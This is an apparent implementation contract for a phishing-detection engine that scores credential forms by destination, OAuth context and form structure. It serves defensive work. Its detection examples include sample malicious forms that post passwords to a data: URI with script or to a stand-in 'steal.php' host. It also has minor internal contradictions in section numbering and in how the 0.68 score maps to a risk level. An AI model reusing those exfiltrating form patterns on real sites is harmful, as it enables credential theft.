# Task 4: Credential Risk Engine - Implementation Contract (Version 2)

**Module**: PhishGuard Aegis Phase II - Module 1 (Credential Submission Guardian)  
**Component**: Credential Risk Engine  
**Version**: 2.0.0  
**Date**: 21 November 2026  
**Status**: Ready for Implementation  
**Prerequisites**: Tasks 1-3 Complete (Commits: 7c74f57, f6e94da, 7612221)

**REVISION HISTORY**:
- Version 1.0 (21 November 2026): Initial contract with factual errors and flawed risk model
- Version 2.0 (21 November 2026): Corrected contract based on actual source verification and improved risk model

---

## 1. Executive Summary

The **Credential Risk Engine** aggregates evidence from Tasks 1-3 (HTML Parser, Field Detector, URL Analyzer) to assess the phishing risk of credential submission forms. This contract defines the implementation specification using **verified function names**, **actual ensemble integration points**, and a **context-aware grouped risk model**.

**Implementation Approach**: Evidence contribution to existing `/api/analyze-ensemble/` endpoint (no meta-learner retraining in Task 4).

**Estimated Effort**: 10-14 hours (solo developer) - revised from V1 due to ensemble integration complexity.

**Key Corrections from V1**:
- ✅ Uses actual function names (`extract_forms`, `analyze_form_fields`, `analyze_form_destination`)
- ✅ Uses actual ensemble structure (`engine_status`, `xai.risk_factors`, `xai.credential_features`)
- ✅ Integrates with actual `/api/analyze-ensemble/` endpoint (not fictional `/api/analyze`)
- ✅ Implements grouped contextual risk model (not naive additive scoring)
- ✅ Removes non-phishing factors (autocomplete settings, missing labels)
- ✅ Adds OAuth/SSO flow detection

**Integration Verification Status:**

This contract describes Task 4's integration with existing modules. Verification terminology:

- **Static interface inspection** ✅ **COMPLETE**: Function signatures and data structures verified by reading source code
- **Unit-tested module behavior** ✅ **COMPLETE**: Tasks 1-3 have 168 passing unit tests
- **Integration-tested pipeline** ⚠️ **PENDING**: Full pipeline test (HTML → forms → fields → URL → risk) will be added in Task 4
- **End-to-end API verification** ⚠️ **PENDING**: `/api/analyze-ensemble/` runtime integration testing will occur after Task 4 implementation

Task 4 is NOT end-to-end verified before implementation—this contract provides the specification for that implementation.

---

## 2. Functional Requirements

### 2.1 Core Capabilities

1. **Evidence Aggregation**
   - Accept output from `extract_forms`, `analyze_form_fields`, `analyze_form_destination`
   - Combine structural, semantic, and destination signals
   - Generate unified risk assessment per form

2. **Contextual Risk Assessment**
   - Use grouped evidence model (not additive)
   - Detect OAuth/SSO flows and adjust risk accordingly
   - Distinguish public vs private IP destinations
   - Avoid double-counting correlated signals

3. **Ensemble Evidence Generation**
   - Format evidence for existing `engine_status` structure
   - Contribute to `xai.risk_factors` array
   - Provide `xai.credential_features` for explainability
   - Align with Phase I evidence conventions

4. **Multiple Form Support**
   - Process all forms on a page independently
   - Aggregate page-level risk from form-level assessments
   - Identify highest-risk form and justify selection
   - Handle empty credential form scenario gracefully

### 2.2 Out of Scope (Phase II Module 2+)

- Meta-learner retraining with credential guardian features
- Real-time form interception/blocking
- User credential protection (vault integration)
- Dynamic JavaScript form submission tracking

---

## 3. Input Contract (CORRECTED)

### 3.1 Required Inputs

```python
# Input: Raw HTML and page URL (Task 4 orchestrates module calls internally)
class CredentialRiskInput(TypedDict):
    page_url: str         # Original page URL
    html_content: str     # Raw HTML source from domain_service.analyze_domain(include_html=True)
```

**HTML Source Specification:**

HTML content MUST be obtained from:
```python
from domain_module.domain_service import analyze_domain

# Request HTML capture explicitly
domain_result = analyze_domain(url, include_html=True)
html_content = domain_result.get('html_content')  # May be None if unavailable
```

**Important:** Screenshot pipeline output is NOT HTML and cannot substitute for HTML capture. Screenshots produce image data, not parseable HTML source.

**Task 4 Orchestration** (internal to risk engine):
```python
from credential_module.html_parser import extract_forms  # CORRECTED from parse_forms
from credential_module.field_detector import analyze_form_fields  # CORRECTED from analyze_fields
from credential_module.url_analyzer import analyze_form_destination

# Step 1: Parse forms
parsed_forms = extract_forms(html_content)  # Returns List[Dict]

# Step 2: Analyze fields
for form in parsed_forms:
    field_analysis = analyze_form_fields(form)  # Returns Dict
    if field_analysis['has_credentials']:
        # Step 3: Generate form identifier
        form_id = form.get('id') or form.get('name') or f"form_{form['form_index']}"
        
        # Step 4: Analyze URL
        url_analysis = analyze_form_destination(form, page_url, form_identifier=form_id)
```

### 3.2 Input Validation Requirements

- `html_content` must be non-empty string (if provided)
- `page_url` must be valid URL format
- Malformed HTML must not crash (return partial assessment)
- Missing HTML must be handled gracefully (unavailable status, not error)
- No credential forms must return completed status with zero risk (not error)
- Failed URL analysis must return low-confidence assessment (not assumed safe)

### 3.3 Unavailable State Handling

The risk engine MUST distinguish between analysis completion states and data availability states:

**Missing HTML ≠ Safe:** When HTML is unavailable, return `status: "unavailable"` with confidence 0.0, NOT a safe/clean assessment.

**No Forms ≠ Benign:** A page with no forms does not establish website safety, only that no credential forms were detected on this specific page.

### 3.3 Data Flow Diagram

```
HTML Source (from domain_service.analyze_domain(include_html=True))
    ↓
extract_forms(html) → List[ParsedForm]
    ↓
analyze_form_fields(form) → FieldAnalysis (for each form)
    ↓  (filter: has_credentials == True)
analyze_form_destination(form, page_url, form_id) → URLAnalysis
    ↓
CredentialRiskEngine.assess_page() → PageRiskAssessment
    ↓
generate_ensemble_evidence() → EnsembleEvidence
    ↓
Integrate into /api/analyze-ensemble/ Response
```

---

## 4. Output Contract (CORRECTED)

### 4.1 Primary Output Structure

```python
class FormRiskAssessment(TypedDict):
    """Risk assessment for a single credential form."""
    form_identifier: str              # Unique within page (see section 4.3)
    risk_score: float                 # 0.0-1.0 (NOT a calibrated probability)
    confidence: float                 # 0.0-1.0 (evidence reliability, not # of factors)
    data_completeness: float          # 0.0-1.0 (% of analysis modules successful)
    risk_level: str                   # "critical" | "high" | "medium" | "low" | "minimal"
    primary_risks: List[RiskFactor]   # Top contributing factors (ordered by severity)
    evidence_summary: str             # Human-readable 2-3 sentence explanation
    
    # Detailed evidence for XAI
    field_evidence: Dict[str, Any]    # From analyze_form_fields
    url_evidence: Dict[str, Any]      # From analyze_form_destination
    structural_evidence: Dict[str, Any]  # From extract_forms
    
    # Metadata
    assessed_at: str                  # ISO 8601 timestamp
    engine_version: str               # "1.3.0" (version after Task 4)
    analysis_status: str              # "completed" | "partial" | "failed"


class RiskFactor(TypedDict):
    """Individual risk contributor."""
    factor_id: str         # e.g., "cross_origin_password", "public_ip_destination"
    severity: str          # "critical" | "high" | "medium" | "low"
    description: str       # Human-readable explanation
    evidence: Dict[str, Any]  # Supporting data
    confidence: float      # 0.0-1.0 (confidence in this specific finding)


class PageRiskAssessment(TypedDict):
    """Aggregated risk assessment for entire page."""
    page_url: str
    overall_risk_score: float         # Highest form score (0.0 if no forms/credentials)
    overall_confidence: float         # Weighted average confidence
    data_completeness: float          # Average completeness across forms
    total_forms: int
    credential_forms: int             # Forms with detected credentials
    highest_risk_form: Optional[str]  # form_identifier of most suspicious form
    form_assessments: List[FormRiskAssessment]
    analysis_status: str              # "completed" | "partial" | "failed" | "unavailable"
    status_reason: str                # Reason code (see section 3.4)
    assessed_at: str
    engine_version: str
```

### 3.4 Analysis Status and Reason Codes

The `analysis_status` and `status_reason` fields distinguish between different analysis outcomes:

| Status | Reason Code | Risk Score | Confidence | Completeness | Meaning |
|--------|-------------|------------|------------|--------------|---------|
| `completed` | `no_forms_detected` | 0.0 | 1.0 | 1.0 | HTML parsed successfully, no forms found |
| `completed` | `no_credential_forms_detected` | 0.0 | 0.9 | 1.0 | Forms found but none contain credentials |
| `completed` | `credentials_clean` | 0.05 | 0.85 | 1.0 | Credential forms found, no suspicious destinations |
| `completed` | `credentials_suspicious` | 0.15-1.0 | 0.6-0.95 | 0.67-1.0 | Suspicious patterns detected |
| `partial` | `url_analysis_failed` | varies | 0.3-0.7 | 0.5-0.83 | HTML/fields parsed, URL analysis incomplete |
| `failed` | `parser_error` | 0.0 | 0.2 | 0.0 | HTML parsing failed |
| `unavailable` | `html_unavailable` | 0.0 | 0.0 | 0.0 | No HTML provided by domain service |
| `unavailable` | `html_capture_failed` | 0.0 | 0.3 | 0.33 | Domain service attempted but failed HTML capture |
| `unavailable` | `html_size_exceeded` | 0.0 | 0.5 | 0.5 | HTML exceeds 5MB limit |
| `unavailable` | `unsupported_content_type` | 0.0 | 0.5 | 0.5 | Response not text/html |

**Critical Principle:** Missing HTML or analysis errors produce `unavailable` or `failed` status with confidence near zero. They NEVER produce a "safe" or "clean" assessment.

### 3.5 Form Identifier Strategy

Form identifiers must be unique within a page assessment. The generation strategy is:

**Priority Order:**
1. Form `id` attribute (if present and unique within page)
2. Form `name` attribute (if present and unique within page)
3. `form_{form_index}` using zero-based index (deterministic fallback)

**Collision Handling:**

If multiple forms share the same `id` or `name`, append `_{count}` suffix to subsequent duplicates:
```python
seen_identifiers = set()
for form in forms:
    candidate = form.get('id') or form.get('name') or f"form_{form['form_index']}"
    
    # Handle duplicates
    if candidate in seen_identifiers:
        counter = 1
        while f"{candidate}_{counter}" in seen_identifiers:
            counter += 1
        identifier = f"{candidate}_{counter}"
    else:
        identifier = candidate
    
    seen_identifiers.add(identifier)
```

**Example:**
- Form with id="login" → identifier: `login`
- Form with id="login" (duplicate) → identifier: `login_1`
- Form with name="search" → identifier: `search`
- Form with no id/name, index 0 → identifier: `form_0`

### 4.2 Ensemble Integration Format (CORRECTED)

```python
class EnsembleEvidence(TypedDict):
    """Evidence contribution to /api/analyze-ensemble/ response."""
    
    # For ensemble_response['engine_status']['credential_guardian']
    engine_status: Dict[str, Any] = {
        "status": str,  # "available" | "unavailable" | "error"
        "reason": str,  # e.g., "No credential forms detected" or error message
        "applicable": bool  # False if no credential forms, True otherwise
    }
    
    # For ensemble_response['xai']['risk_factors'] (append to existing list)
    risk_factors: List[Dict[str, Any]] = [
        {
            "title": str,  # e.g., "Cross-Origin Password Submission"
            "description": str,  # Human-readable explanation
            "severity": str,  # "critical" | "high" | "medium" | "low"
            "source": "credential_guardian"  # Fixed value
        }
    ]
    
    # For ensemble_response['xai']['credential_features'] (new key)
    credential_features: List[Dict[str, Any]] = [
        {
            "feature": str,  # e.g., "cross_origin_submit"
            "value": Any,  # True/False or numeric value
            "weight": float,  # Not used in scoring, just for explanation
            "description": str  # Human-readable
        }
    ]
    
    # For ensemble_response['individual_scores_percent']['credential_guardian'] (optional)
    score_percent: Optional[float]  # 0-100, if we want to contribute to meta-learner
    
    # Confidence in our assessment
    confidence_percent: float  # 0-100
```

**Integration Point**: Add credential guardian evidence to existing ensemble response structure (from `fusion_engine.py`).

---

## 5. Risk Assessment Model (REVISED)

### 5.1 Design Principles

**CHANGED FROM V1**:
1. ❌ Removed naive additive scoring (`sum(factor.weight)`)
2. ✅ Grouped contextual assessment (combination rules)
3. ❌ Removed non-phishing factors (autocomplete, labels, minimal fields)
4. ✅ Added OAuth/SSO flow detection
5. ✅ Distinguish public vs private IPs
6. ✅ Avoid double-counting correlated signals

**Core Principles**:
- Risk score is a **heuristic**, not a calibrated probability
- Confidence reflects **evidence reliability**, not number of factors
- Data completeness tracks **analysis success rate**
- Context matters: OAuth flows are mitigating evidence
- Missing evidence ≠ safe (low confidence instead)

### 5.2 Evidence Categories

**Destination Evidence**:
- Cross-origin password submission
- Public IP address destination
- Private IP address destination (internal network)
- Dangerous URL scheme (data:, javascript:)
- Brand impersonation (high-confidence only)

**Form Structure Evidence**:
- Hidden credential fields
- Suspicious field naming patterns
- Submit button action overrides (cross-origin)

**Contextual Evidence (Mitigating)**:
- Recognized identity provider destination
- OAuth/SSO flow indicators
- Same-domain (different subdomain)

**REMOVED from V1** (not phishing indicators):
- ❌ Password autocomplete settings (security hygiene, not phishing)
- ❌ Missing field labels (accessibility issue, not phishing)
- ❌ Minimal credential fields (legitimate logins have 2 fields)

### 5.3 Risk Factors (REVISED)

#### Critical Risk Factors (0.85-0.95)

**1. data_uri_credential_form**
- **Condition**: Credential form with `data:` URI action
- **Severity**: Critical
- **Context**: No mitigating factors
- **Description**: "Credential form submits to data URI (immediate data exfiltration)"
- **Example**:
  ```html
  <form action="data:text/html,<script>alert(document.forms[0])</script>">
    <input type="password">
  </form>
  ```

**2. javascript_uri_credential_form**
- **Condition**: Credential form with `javascript:` URI action
- **Severity**: Critical
- **Context**: No mitigating factors
- **Description**: "Credential form submits to JavaScript URI (code execution)"

**3. public_ip_destination_with_credentials**
- **Condition**: Credential form submits to public IP address (not private range)
- **Severity**: Critical
- **Context**: Not mitigated by same-domain
- **Description**: "Credential form submits to public IP address (IP: {ip})"
- **Example**: `action="http://203.0.113.42/steal.php"`

#### High Risk Factors (0.70-0.80)

**4. cross_origin_password_with_brand_mismatch**
- **Condition**: Password form + cross-origin + high-confidence brand mismatch
- **Severity**: High
- **Context**: NOT OAuth flow, NOT recognized provider
- **Description**: "Password form submits to different domain with brand impersonation ({page_domain} → {action_domain}, brand: {brand})"
- **Example**: Page "secure-paypal-login.com" submits to "evil.com" with "paypal" keyword

**5. cross_origin_password_non_whitelisted**
- **Condition**: Password form + cross-origin + NOT recognized OAuth provider
- **Severity**: High
- **Context**: Not data/javascript URI (those are critical)
- **Description**: "Password form submits to different domain ({page_domain} → {action_domain})"
- **Mitigation**: Reduced if OAuth flow indicators present

#### Medium Risk Factors (0.40-0.60)

**6. private_ip_destination**
- **Condition**: Form submits to private IP range (10.x, 172.16.x, 192.168.x)
- **Severity**: Medium
- **Context**: Could be legitimate internal auth or phishing in corporate network
- **Description**: "Credential form submits to private network IP ({ip})"

**7. hidden_credential_form**
- **Condition**: Credential form with display:none or all fields hidden
- **Severity**: Medium
- **Context**: Could be legitimate (CSRF form) or malicious
- **Description**: "Credential form is hidden from user view"

**8. submit_button_cross_origin_override**
- **Condition**: Submit button formaction overrides to different origin
- **Severity**: Medium
- **Context**: Main action is same-origin but button redirects elsewhere
- **Description**: "Submit button redirects credentials to different domain ({button_action})"

#### Low Risk Factors (0.20-0.30)

**9. suspicious_field_names**
- **Condition**: Field names are obfuscated (x1, data[], etc.)
- **Severity**: Low
- **Context**: Weak signal, many false positives
- **Description**: "Credential fields use obfuscated names: {names}"

**10. external_redirect_parameter**
- **Condition**: Action URL contains redirect parameter (redirect_url, return_to, etc.)
- **Severity**: Low
- **Context**: Common in OAuth, but can enable open redirect
- **Description**: "Form action contains external redirect parameter"

### 5.4 OAuth/SSO Flow Detection and Mitigation

**Provider Recognition** (exact domain matching):
```python
RECOGNIZED_PROVIDERS = {
    'accounts.google.com': {
        'name': 'Google',
        'paths': ['/signin/', '/ServiceLogin', '/o/oauth2/', '/auth'],
        'confidence': 'high'
    },
    'login.microsoftonline.com': {
        'name': 'Microsoft',
        'paths': ['/oauth2/', '/authorize', '/common/'],
        'confidence': 'high'
    },
    'github.com': {
        'name': 'GitHub',
        'paths': ['/login/oauth/', '/authorize', '/login'],
        'confidence': 'high'
    },
    'id.atlassian.com': {
        'name': 'Atlassian',
        'paths': ['/login', '/authorize'],
        'confidence': 'high'
    },
    'appleid.apple.com': {
        'name': 'Apple',
        'paths': ['/auth/', '/sign-in'],
        'confidence': 'high'
    }
}

def detect_oauth_flow(action_url: str, page_url: str) -> Dict[str, Any]:
    """
    Detect OAuth/SSO flows with high confidence.
    
    Returns:
        {
            'is_oauth_flow': bool,
            'provider': Optional[str],
            'confidence': str,  # "high" | "medium" | "low"
            'indicators': List[str]
        }
    """
    parsed = urlparse(action_url)
    hostname = parsed.hostname or ""
    path = parsed.path
    
    # Check exact provider match
    for provider_domain, info in RECOGNIZED_PROVIDERS.items():
        if hostname == provider_domain:
            if any(p in path for p in info['paths']):
                return {
                    'is_oauth_flow': True,
                    'provider': info['name'],
                    'confidence': 'high',
                    'indicators': ['recognized_provider', 'valid_endpoint']
                }
    
    # Check OAuth-like parameters (lower confidence)
    oauth_params = ['client_id', 'redirect_uri', 'response_type', 'scope', 'state']
    query = parsed.query.lower()
    found_params = [p for p in oauth_params if p in query]
    
    if len(found_params) >= 2:
        return {
            'is_oauth_flow': True,
            'provider': None,
            'confidence': 'medium',
            'indicators': ['oauth_parameters'] + found_params
        }
    
    # Check URL path keywords (lowest confidence)
    oauth_keywords = ['oauth', 'sso', 'saml', 'openid', 'authorize', 'token']
    path_lower = path.lower()
    found_keywords = [k for k in oauth_keywords if k in path_lower]
    
    if found_keywords:
        return {
            'is_oauth_flow': True,
            'provider': None,
            'confidence': 'low',
            'indicators': ['path_keywords'] + found_keywords
        }
    
    return {'is_oauth_flow': False}
```

**OAuth Mitigation Precedence Rules:**

OAuth detection provides **contextual mitigation** for legitimate cross-origin authentication flows, but MUST NOT override independent critical evidence:

1. **Critical indicators override OAuth mitigation:**
   - `data:` URI schemes → Score 0.92 (critical) regardless of OAuth signals
   - `javascript:` URI schemes → Score 0.92 (critical) regardless of OAuth signals
   - Public IP destinations → Score 0.92 (critical) regardless of OAuth signals
   - **Rationale:** These are immediate attack vectors that OAuth context cannot justify

2. **OAuth mitigates cross-origin suspicion only:**
   - High-confidence OAuth (recognized provider + valid path) → Score 0.15 (minimal)
   - Medium-confidence OAuth (OAuth parameters present) → Score 0.35 (low)
   - Low-confidence OAuth (keywords only) → No automatic mitigation
   - **Rationale:** OAuth legitimizes cross-origin credential submission for known providers

3. **OAuth does NOT mitigate unrelated severe indicators:**
   - Hidden credential forms remain suspicious (score 0.45) even with OAuth destination
   - Brand mismatch combined with OAuth requires manual inspection
   - Multiple credential forms (harvesting pattern) not mitigated by OAuth
   - **Rationale:** OAuth authenticates destination, not form presentation tactics

4. **Conflict resolution (OAuth + brand mismatch):**
   ```python
   if has_brand_mismatch and oauth_detection['confidence'] == 'high':
       # Example: Page claims to be "PayPal" but submits to accounts.google.com
       # This is suspicious - Google OAuth shouldn't be on a PayPal-branded page
       return (0.65, "OAuth provider mismatch with page branding (needs inspection)")
   ```

**Confidence Thresholds:**
- **High**: Exact provider domain + valid endpoint path (e.g., `accounts.google.com/o/oauth2/`)
- **Medium**: 2+ OAuth parameters (`client_id`, `redirect_uri`, `response_type`, `scope`, `state`)
- **Low**: 1+ OAuth keywords in path (`oauth`, `sso`, `authorize`)

### 5.5 Grouped Risk Scoring (REVISED)

**CHANGED FROM V1**: No more naive `sum(factor.weight)` scoring.

**Score-to-Severity Mapping:**
| Risk Score | Risk Level | Severity | Description |
|------------|------------|----------|-------------|
| 0.85-1.0 | Critical | Critical | Immediate attack indicators (data: URI, javascript: URI, public IP) |
| 0.75-0.84 | Critical | High | Cross-origin + high-confidence brand impersonation |
| 0.55-0.74 | High | High | Cross-origin to unrecognized domain, multiple medium factors |
| 0.35-0.54 | Medium | Medium | Single medium factor, subdomain mismatch, low OAuth confidence |
| 0.15-0.34 | Low | Low | Weak signals, OAuth medium confidence |
| 0.05-0.14 | Minimal | Minimal | OAuth high confidence, no suspicious signals |
| 0.0-0.04 | Safe | - | No forms or no credentials detected |

**Note:** Scores 0.82 (brand mismatch) and 0.68 (cross-origin non-whitelisted) both map to "critical" risk level despite being in the 0.55-0.84 range. This acknowledges high confidence in malicious intent for these specific patterns.

```python
def calculate_risk_score(
    detected_factors: List[RiskFactor],
    oauth_detection: Dict[str, Any],
    form_data: Dict[str, Any]
) -> Tuple[float, str]:
    """
    Calculate risk score using grouped contextual rules.
    
    Returns:
        (risk_score: float, reason: str)
    """
    # Rule 1: CRITICAL FLAGS (immediate high risk, OAuth does NOT mitigate)
    critical_flags = [
        'data_uri_credential_form',
        'javascript_uri_credential_form',
        'public_ip_destination_with_credentials'
    ]
    
    for factor in detected_factors:
        if factor['factor_id'] in critical_flags:
            return (0.92, f"Critical: {factor['description']}")
    
    # Rule 2: OAUTH FLOW (contextual mitigation for cross-origin only)
    if oauth_detection['is_oauth_flow']:
        if oauth_detection['confidence'] == 'high':
            # Recognized provider like Google/Microsoft - minimal risk
            # BUT: Check for brand mismatch (shouldn't have Google OAuth on PayPal-branded page)
            has_brand_mismatch = any(f['factor_id'] == 'cross_origin_password_with_brand_mismatch' 
                                     for f in detected_factors)
            if has_brand_mismatch:
                return (0.65, "OAuth provider mismatch with page branding")
            return (0.15, f"Legitimate OAuth flow: {oauth_detection['provider']}")
        elif oauth_detection['confidence'] == 'medium':
            # Has OAuth parameters but unknown provider - low-medium risk
            return (0.35, "Possible OAuth flow (medium confidence)")
        else:
            # Low confidence OAuth indicators - don't treat as safe
            pass  # Continue to next rules
    
    # Rule 3: HIGH RISK COMBINATIONS
    has_cross_origin = any(f['factor_id'].startswith('cross_origin_password') for f in detected_factors)
    has_brand_mismatch = any(f['factor_id'] == 'cross_origin_password_with_brand_mismatch' for f in detected_factors)
    
    if has_brand_mismatch:
        # Cross-origin + brand impersonation (not OAuth) - critical severity
        return (0.82, "Cross-origin password submission with brand impersonation")
    
    if has_cross_origin:
        # Cross-origin without brand mismatch or OAuth - high severity
        return (0.68, "Cross-origin password submission to unrecognized domain")
    
    # Rule 4: MEDIUM RISK ACCUMULATION
    medium_factors = [f for f in detected_factors if f['severity'] == 'medium']
    if len(medium_factors) >= 2:
        # Multiple medium signals compound
        descriptions = [f['description'] for f in medium_factors[:2]]
        return (0.55, f"Multiple suspicious indicators: {'; '.join(descriptions)}")
    elif len(medium_factors) == 1:
        return (0.45, medium_factors[0]['description'])
    
    # Rule 5: LOW RISK SIGNALS
    low_factors = [f for f in detected_factors if f['severity'] == 'low']
    if low_factors:
        # Low signals don't compound much
        return (0.25, f"Weak suspicious indicators detected: {low_factors[0]['description']}")
    
    # Rule 6: NO SUSPICIOUS SIGNALS
    return (0.05, "No suspicious credential submission patterns detected")
```

### 5.6 Confidence Calculation (REVISED)

**CHANGED FROM V1**: Confidence is evidence reliability, NOT number of factors.

```python
def calculate_confidence(
    form_data: Dict[str, Any],
    field_analysis: Dict[str, Any],
    url_analysis: Dict[str, Any],
    detected_factors: List[RiskFactor]
) -> float:
    """
    Calculate confidence in the risk assessment.
    
    Confidence reflects:
    - Data completeness (did analysis succeed?)
    - Signal clarity (unambiguous findings?)
    - Evidence reliability (high-confidence factors?)
    
    NOT:
    - Number of factors detected
    - Risk score magnitude
    """
    confidence = 1.0
    
    # Factor 1: URL analysis completeness
    if url_analysis.get('analysis_status') == 'failed':
        confidence *= 0.4  # Major penalty - can't assess destination
    elif url_analysis.get('analysis_status') == 'partial':
        confidence *= 0.7  # Moderate penalty - incomplete destination data
    
    # Factor 2: Field detection clarity
    has_password = any('password' in str(f).lower() for f in field_analysis.get('detected_fields', []))
    has_username = any('username' in str(f).lower() or 'email' in str(f).lower() 
                       for f in field_analysis.get('detected_fields', []))
    
    if not has_password:
        confidence *= 0.6  # Uncertain if credentials present
    elif not has_username:
        confidence *= 0.8  # Password but no username (ambiguous)
    
    # Factor 3: Factor-specific confidence
    if detected_factors:
        avg_factor_confidence = sum(f.get('confidence', 0.8) for f in detected_factors) / len(detected_factors)
        confidence *= avg_factor_confidence
    
    # Factor 4: Boost for high-confidence findings
    has_critical_finding = any(f['severity'] == 'critical' for f in detected_factors)
    if has_critical_finding:
        confidence = min(confidence * 1.2, 1.0)  # Boost confidence
    
    return max(confidence, 0.1)  # Minimum 0.1 confidence
```

### 5.7 Data Completeness Tracking (NEW)

```python
def calculate_data_completeness(
    url_analysis: Dict[str, Any],
    field_analysis: Dict[str, Any]
) -> float:
    """
    Track what % of analysis succeeded.
    
    Separate from confidence - this is purely about technical success.
    """
    completeness = 0.0
    
    # HTML parsing (always succeeds if we got here)
    completeness += 0.33
    
    # Field detection (always succeeds)
    completeness += 0.33
    
    # URL analysis
    status = url_analysis.get('analysis_status', 'failed')
    if status == 'completed':
        completeness += 0.34
    elif status == 'partial':
        completeness += 0.17
    # else: 0 for failed
    
    return completeness
```

### 5.8 Risk Level Mapping

```python
def get_risk_level(risk_score: float) -> str:
    """
    Map score to categorical risk level.
    
    Note: Scores 0.82 and 0.68 produce "critical" despite being below 0.85 threshold
    due to high confidence in malicious intent for these specific patterns.
    """
    # Special cases (high-confidence malicious patterns)
    if 0.68 <= risk_score <= 0.84:
        return "critical"  # Cross-origin with/without brand mismatch
    
    # Standard mapping
    if risk_score >= 0.85:
        return "critical"
    elif risk_score >= 0.55:
        return "high"
    elif risk_score >= 0.35:
        return "medium"
    elif risk_score >= 0.15:
        return "low"
    else:
        return "minimal"
```

---

## 6. Implementation Specifications

### 6.1 Module Structure

```
phishguard/backend/credential_module/
├── __init__.py                   # Update to v1.3.0, export CredentialRiskEngine
├── html_parser.py                # Unchanged (Task 1)
├── field_detector.py             # Unchanged (Task 2)
├── url_analyzer.py               # Unchanged (Task 3)
└── risk_engine.py                # NEW - Task 4 implementation
```

### 6.2 Public API

```python
class CredentialRiskEngine:
    """Task 4: Aggregates evidence and assesses credential submission risk."""
    
    def __init__(self, logger: Optional[logging.Logger] = None):
        """
        Initialize risk engine with optional custom logger.
        
        Args:
            logger: Custom logger instance (default: creates phishguard.credential_guardian logger)
        """
        self.logger = logger or logging.getLogger("phishguard.credential_guardian")
        self.version = "1.3.0"
    
    def assess_page(
        self,
        page_url: str,
        html_content: str
    ) -> Dict[str, Any]:
        """
        Assess credential submission risk for all forms on a page.
        
        Orchestrates entire analysis pipeline:
        1. extract_forms(html_content)
        2. analyze_form_fields(form) for each form
        3. analyze_form_destination(form, page_url, form_id) for credential forms
        4. Risk scoring with grouped contextual rules
        5. Page-level aggregation
        
        Args:
            page_url: Original page URL (for cross-origin comparison)
            html_content: Raw HTML source (from domain intelligence or screenshot)
        
        Returns:
            PageRiskAssessment dict (see Output Contract section 4.1)
        
        Raises:
            ValueError: If page_url is invalid or html_content is empty
        
        Example:
            >>> engine = CredentialRiskEngine()
            >>> assessment = engine.assess_page(
            ...     "https://example.com/login",
            ...     html_content
            ... )
            >>> print(assessment['overall_risk_score'])
            0.85
        """
        pass
    
    def generate_ensemble_evidence(
        self,
        page_assessment: Dict[str, Any]
    ) -> Dict[str, Any]:
        """
        Convert page assessment to ensemble-compatible evidence format.
        
        Transforms internal assessment to match ensemble module expectations:
        - engine_status for credential_guardian
        - risk_factors for xai.risk_factors
        - credential_features for xai.credential_features
        - score_percent for individual_scores_percent (optional)
        
        Args:
            page_assessment: Output from assess_page()
        
        Returns:
            EnsembleEvidence dict (see Output Contract section 4.2)
        
        Example:
            >>> evidence = engine.generate_ensemble_evidence(assessment)
            >>> print(evidence['engine_status']['status'])
            'available'
            >>> print(len(evidence['risk_factors']))
            2
        """
        pass
```

### 6.3 Internal Methods (Private)

```python
def _detect_risk_factors(
    self,
    form_data: Dict[str, Any],
    field_analysis: Dict[str, Any],
    url_analysis: Dict[str, Any]
) -> List[RiskFactor]:
    """
    Identify all applicable risk factors for a form.
    
    Checks each risk factor condition and returns list of detected factors.
    Includes OAuth flow detection to filter false positives.
    """
    pass

def _detect_oauth_flow(
    self,
    action_url: str,
    page_url: str
) -> Dict[str, Any]:
    """
    Detect OAuth/SSO flows using provider recognition and URL patterns.
    
    Returns dict with is_oauth_flow, provider, confidence, indicators.
    """
    pass

def _calculate_risk_score(
    self,
    detected_factors: List[RiskFactor],
    oauth_detection: Dict[str, Any],
    form_data: Dict[str, Any]
) -> Tuple[float, str]:
    """
    Calculate risk score using grouped contextual rules.
    
    Returns (score, reason) tuple.
    """
    pass

def _calculate_confidence(
    self,
    form_data: Dict[str, Any],
    field_analysis: Dict[str, Any],
    url_analysis: Dict[str, Any],
    detected_factors: List[RiskFactor]
) -> float:
    """
    Calculate confidence in risk assessment based on evidence reliability.
    
    Returns confidence score 0.0-1.0.
    """
    pass

def _calculate_data_completeness(
    self,
    url_analysis: Dict[str, Any],
    field_analysis: Dict[str, Any]
) -> float:
    """
    Calculate what % of analysis succeeded (technical completeness).
    
    Returns completeness 0.0-1.0.
    """
    pass

def _generate_evidence_summary(
    self,
    risk_score: float,
    risk_level: str,
    detected_factors: List[RiskFactor]
) -> str:
    """
    Generate 2-3 sentence human-readable explanation.
    
    Returns formatted summary string.
    """
    pass

def _extract_structural_evidence(
    self,
    form_data: Dict[str, Any]
) -> Dict[str, Any]:
    """
    Extract relevant structural features from parsed form for XAI.
    
    Returns dict with total_fields, input_types, has_submit_button, etc.
    """
    pass

def _aggregate_page_risk(
    self,
    form_assessments: List[Dict[str, Any]]
) -> Tuple[float, float, float, Optional[str], str]:
    """
    Calculate page-level risk from form-level assessments.
    
    Returns (overall_score, overall_confidence, overall_completeness, highest_risk_form_id, status).
    """
    pass

def _generate_form_identifier(
    self,
    form: Dict[str, Any]
) -> str:
    """
    Generate consistent form identifier (priority: id > name > form_index).
    
    Returns form identifier string.
    """
    return form.get('id') or form.get('name') or f"form_{form.get('form_index', 0)}"
```

---

## 7. Security Requirements

### 7.1 Critical Requirements

1. **No Network Access**
   - Risk engine must NOT make any network calls
   - All URL analysis must use data from Task 3 (url_analyzer)
   - Verify with `@patch('socket.socket')` in tests (context manager style)

2. **Input Validation**
   - Validate page_url format (reject None, empty, malformed)
   - Validate html_content is non-empty string
   - Sanitize all strings before logging (remove query params from URLs)

3. **Error Handling**
   - Never expose internal paths/stack traces in output
   - Log errors with context but return graceful partial assessments
   - Handle missing/malformed data without crashing

4. **Data Privacy**
   - Never log field values (only field names/types)
   - Sanitize URLs before logging (remove query parameters)
   - No PII in evidence summaries
   - Never store or transmit actual credential values

### 7.2 Secure Coding Patterns

```python
# Input validation
def assess_page(self, page_url: str, html_content: str) -> Dict[str, Any]:
    if not page_url or not isinstance(page_url, str):
        raise ValueError("page_url must be non-empty string")
    
    if not html_content or not isinstance(html_content, str):
        raise ValueError("html_content must be non-empty string")
    
    # Validate URL format
    try:
        parsed = urlparse(page_url)
        if not parsed.scheme or not parsed.netloc:
            raise ValueError(f"Invalid URL format: {page_url}")
    except Exception as e:
        raise ValueError(f"Invalid page_url: {e}")

# Safe logging (sanitize URLs)
def _sanitize_url_for_logging(self, url: str) -> str:
    """Remove query parameters and fragments from URL before logging."""
    try:
        parsed = urlparse(url)
        sanitized = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
        return sanitized
    except:
        return "[invalid URL]"
